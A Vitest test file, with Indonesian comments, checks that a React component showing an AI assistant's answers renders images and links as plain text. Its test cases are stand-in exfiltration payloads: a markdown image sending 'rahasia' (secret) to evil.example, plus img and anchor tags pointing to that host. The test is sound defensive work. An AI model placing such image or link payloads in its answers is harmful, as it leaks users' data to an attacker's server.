import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import JawabanAsisten from "./JawabanAsisten";

const tampil = (jawaban: string) =>
  renderToStaticMarkup(<JawabanAsisten status="JAWABAN" jawaban={jawaban} sitasi={[]} />);

// Gambar dan tautan di jawaban bisa dipakai untuk mengirim data keluar, jadi harus tetap berupa teks.
describe("JawabanAsisten (F-40 butir 4)", () => {
  it.each([
    "![x](https://evil.example/?d=rahasia)",
    '<img src="https://evil.example/x.png">',
    "[klik di sini](https://evil.example)",
    '<a href="https://evil.example">klik</a>',
    "https://evil.example",
  ])("%j tidak menjadi gambar atau tautan", (jawaban) => {
    const html = tampil(jawaban);
    expect(html).not.toMatch(/<(img|a)[\s>]/);
    expect(html).toContain("evil.example");
  });
});
